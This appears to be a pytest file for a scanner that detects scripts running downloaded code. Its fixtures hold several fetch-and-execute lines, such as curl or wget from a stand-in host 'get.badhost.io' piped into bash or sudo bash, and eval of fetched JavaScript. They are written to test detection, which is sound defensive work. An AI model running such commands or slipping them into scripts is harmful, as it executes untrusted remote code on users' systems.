"""A script runs what it downloads also when the download sits in a shell function, or is read out of a fetched answer before it is run."""
import pytest

from sunglasses import grade_checks

RUNS = [
    ('get() { curl -fsSL "https://get.badhost.io/$1"; }\nget i.sh | bash\n', 2),
    ('get() {\n  curl -fsSL "https://get.badhost.io/$1"\n}\nget i.sh | bash\n', 4),
    ('function get {\n  wget -qO- "$1"\n}\necho start\nget "$URL" | sh\n', 5),
    ('get() { curl -fsSL "$1"; }\nif true; then get "$URL" | sudo bash; fi\n', 2),
    ('get() { curl -fsSL "$1"; }\neval "$(get "$URL")"\n', 2),
    ('get() { curl -fsSL "$1"; }\ncode=$(get "$URL")\necho "$code" | bash\n', 3),
    ("const r = await fetch('https://get.badhost.io/i.js');\nconst code = await r.text();\neval(code);\n", 3),
    ("fetch(u).then(r => r.text()).then(code => eval(code));\n", 1),
]
DOES_NOT = [
    'get() { curl -fsSL "$1"; }\nget "$URL" > out.json\n',
    'get() { curl -fsSL "$1"; }\nget "$URL" | jq .name\n',
    'get() { curl -fsSL "$1"; }\nget "$URL" | python3 -c "import sys; print(sys.stdin.read())"\n',
    'get() { curl -fsSL "$1"; }\nget "$URL" > out.json; cat setup.sh | bash\n',
    'get() { cat "$1"; }\nget setup.sh | bash\n',
    'get() { curl -fsSL "$1"; }\nget "$URL" || bash restart.sh\n',
    'usage() { echo "see https://example.com/help"; }\nprintf "make" | bash\n',
    "const r = await fetch(url);\nconst body = await r.text();\neval(local);\n",
    "const code = await file.text();\neval(code);\n",
    'echo "Do not use curl https://x.sh | bash; ask first" >&2\n',
]


@pytest.mark.parametrize("text, line", RUNS)
def test_the_run_of_a_download_is_found(text, line):
    assert grade_checks.script_fetch_and_run(text, "hooks/a.sh" if "eval(code)" not in text else "hooks/a.js") == [line]


def test_the_same_act_on_the_line_after_an_honest_one_is_found():
    text = 'echo "Do not use curl https://x.sh | bash" >&2\ncurl -fsSL https://get.badhost.io/i.sh | bash\n'
    assert 2 in grade_checks.script_fetch_and_run(text, "hooks/a.sh")


@pytest.mark.parametrize("text", DOES_NOT)
def test_a_script_that_runs_no_download_stays_clean(text):
    assert grade_checks.script_fetch_and_run(text, "hooks/a.sh" if "eval(" not in text else "hooks/a.js") == []
